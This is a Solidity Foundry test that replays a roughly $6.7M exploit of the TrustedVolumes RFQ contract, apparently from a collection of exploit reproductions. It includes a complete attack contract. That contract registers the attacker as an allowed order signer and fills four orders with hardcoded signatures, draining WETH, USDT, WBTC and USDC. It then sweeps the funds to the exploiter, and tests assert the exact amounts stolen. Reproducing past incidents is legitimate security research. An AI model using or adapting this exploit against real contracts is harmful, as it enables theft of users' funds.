// SPDX-License-Identifier: MIT
pragma solidity ^0.8.13;

import {Test} from "forge-std/Test.sol";
import {IERC20} from "forge-std/interfaces/IERC20.sol";

interface ITrustedVolumesRFQ {
    function registerAllowedOrderSigner(address signer, bool allowed) external;
}

interface ITrustedVolumesUSDT {
    function balanceOf(address account) external view returns (uint256);
    function transfer(address to, uint256 amount) external;
}

interface ITrustedVolumesWETH is IERC20 {
    function withdraw(uint256 wad) external;
}

// @KeyInfo - Total Lost : ~$6.7M
// Attack Tx : https://etherscan.io/tx/0xc5c61b3ac39d854773b9dc34bd0cdbc8b5bbf75f18551802a0b5881fcb990513
// Attacker : https://etherscan.io/address/0xC3EBDdEa4f69df717a8f5c89e7cF20C1c0389100
// Attack Contract : https://etherscan.io/address/0xD4D5DB5EC65272B26F756712247281515F211E95
contract TrustedVolumesTest is Test {
    bytes32 internal constant TX_HASH = 0xc5c61b3ac39d854773b9dc34bd0cdbc8b5bbf75f18551802a0b5881fcb990513;
    address internal constant EXPLOITER = 0xC3EBDdEa4f69df717a8f5c89e7cF20C1c0389100;
    address internal constant EXPLOIT_CONTRACT = 0xD4D5DB5EC65272B26F756712247281515F211E95;
    IERC20 internal constant USDC = IERC20(0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48);
    IERC20 internal constant USDT = IERC20(0xdAC17F958D2ee523a2206206994597C13D831ec7);
    IERC20 internal constant WBTC = IERC20(0x2260FAC5E5542a773Aa44fBCfeDf7C193bc2C599);

    function setUp() public {
        vm.createSelectFork("eth", TX_HASH);
        vm.label(EXPLOITER, "Exploiter");
        vm.label(address(USDC), "USDC");
        vm.label(address(USDT), "USDT");
        vm.label(address(WBTC), "WBTC");
    }

    function testExploit() public {
        emit log_named_decimal_uint("[Begin] Attacker USDT before exploit", USDT.balanceOf(EXPLOITER), 6);
        emit log_named_decimal_uint("[Begin] Attacker WBTC before exploit", WBTC.balanceOf(EXPLOITER), 8);
        emit log_named_decimal_uint("[Begin] Attacker USDC before exploit", USDC.balanceOf(EXPLOITER), 6);
        emit log_named_decimal_uint("[Begin] Attacker ETH before exploit", EXPLOITER.balance, 18);
        attack();
        emit log_named_decimal_uint("[End] Attacker USDT after exploit", USDT.balanceOf(EXPLOITER), 6);
        emit log_named_decimal_uint("[End] Attacker WBTC after exploit", WBTC.balanceOf(EXPLOITER), 8);
        emit log_named_decimal_uint("[End] Attacker USDC after exploit", USDC.balanceOf(EXPLOITER), 6);
        emit log_named_decimal_uint("[End] Attacker ETH after exploit", EXPLOITER.balance, 18);
    }

    function attack() public {
        uint256 beforeUsdt = USDT.balanceOf(EXPLOITER);
        uint256 beforeWbtc = WBTC.balanceOf(EXPLOITER);
        uint256 beforeUsdc = USDC.balanceOf(EXPLOITER);
        uint256 beforeEth = EXPLOITER.balance;
        vm.prank(EXPLOITER, EXPLOITER);
        new TrustedVolumesExploit(EXPLOITER);
        assertEq(USDT.balanceOf(EXPLOITER) - beforeUsdt, 206_282_446_876);
        assertEq(WBTC.balanceOf(EXPLOITER) - beforeWbtc, 1_693_910_519);
        assertEq(USDC.balanceOf(EXPLOITER) - beforeUsdc, 1_268_771_488_875);
        assertEq(EXPLOITER.balance - beforeEth, 1_291_161_105_215_879_179_270);
    }
}

contract TrustedVolumesExploit {
    bytes4 internal constant FILL_ORDER_SELECTOR = 0x4112e1c2;
    ITrustedVolumesRFQ internal constant RFQ = ITrustedVolumesRFQ(0xeEeEEe53033F7227d488ae83a27Bc9A9D5051756);
    address internal constant RESOLVER = 0x9bA0CF1588E1DFA905eC948F7FE5104dD40EDa31;
    ITrustedVolumesWETH internal constant WETH = ITrustedVolumesWETH(0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2);
    IERC20 internal constant USDC = IERC20(0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48);
    ITrustedVolumesUSDT internal constant USDT = ITrustedVolumesUSDT(0xdAC17F958D2ee523a2206206994597C13D831ec7);
    IERC20 internal constant WBTC = IERC20(0x2260FAC5E5542a773Aa44fBCfeDf7C193bc2C599);

    constructor(address exploiter) {
        RFQ.registerAllowedOrderSigner(exploiter, true);
        USDC.transferFrom(exploiter, address(this), 4);
        USDC.approve(address(RFQ), 4);

        (bool success,) = address(RFQ).call(
            abi.encodeWithSelector(
                FILL_ORDER_SELECTOR,
                address(USDC),
                address(WETH),
                1,
                1_291_161_105_215_879_179_270,
                address(this),
                RESOLVER,
                1778114888,
                uint256(1),
                uint8(27),
                bytes32(0x4f6496eb7ebd74e91df255d580b631e48513f271c60994253411dcf2e1aeb4c0),
                bytes32(0x0b1ad0f7ff67e96997d22b14aa0908b147b6b71bf76c3ef3f41a9c3a35eda691),
                2
            )
        );
        require(success, "WETH order fill failed");

        (success,) = address(RFQ).call(
            abi.encodeWithSelector(
                FILL_ORDER_SELECTOR,
                address(USDC),
                address(USDT),
                1,
                206_282_446_876,
                address(this),
                RESOLVER,
                1778114888,
                uint256(2),
                uint8(28),
                bytes32(0x957d7e01305f29e1b3c38169aa877e2e3d7250a25363231074f027462cebb0c2),
                bytes32(0x43ee738d4a0abe1f96b78c82cefe32af7ba4ad064f270dd0bf417f33726f4bb8),
                2
            )
        );
        require(success, "USDT order fill failed");

        (success,) = address(RFQ).call(
            abi.encodeWithSelector(
                FILL_ORDER_SELECTOR,
                address(USDC),
                address(WBTC),
                1,
                1_693_910_519,
                address(this),
                RESOLVER,
                1778114888,
                uint256(3),
                uint8(28),
                bytes32(0x39a0cb78995ca12d4999f1594e6fd0cc4c8ad9db63f268c38a6f5297806927c9),
                bytes32(0x04190fdbb1d3a4aa8d58b5125ff293aa8888a9d7891b94dfcecd4500b27b9d27),
                2
            )
        );
        require(success, "WBTC order fill failed");

        (success,) = address(RFQ).call(
            abi.encodeWithSelector(
                FILL_ORDER_SELECTOR,
                address(USDC),
                address(USDC),
                1,
                1_268_771_488_879,
                address(this),
                RESOLVER,
                1778114888,
                uint256(4),
                uint8(27),
                bytes32(0x4a4632981a75d969b349af56527c32e7c153c9e3a0ab6f2342b9ffab6fe099ba),
                bytes32(0x2bcba1cc93023924b884ed8855cb015a87b69010ed217f98e3c2043328451923),
                2
            )
        );
        require(success, "USDC order fill failed");
        sweep(exploiter);
    }

    receive() external payable {}

    function sweep(address exploiter) internal {
        uint256 wethBalance = WETH.balanceOf(address(this));
        WETH.withdraw(wethBalance);
        WETH.balanceOf(address(this));

        uint256 usdtBalance = USDT.balanceOf(address(this));
        USDT.transfer(exploiter, usdtBalance);
        WBTC.transfer(exploiter, WBTC.balanceOf(address(this)));
        USDC.transfer(exploiter, USDC.balanceOf(address(this)));
        (bool success,) = payable(exploiter).call{value: address(this).balance}("");
        require(success, "ETH transfer failed");
    }
}
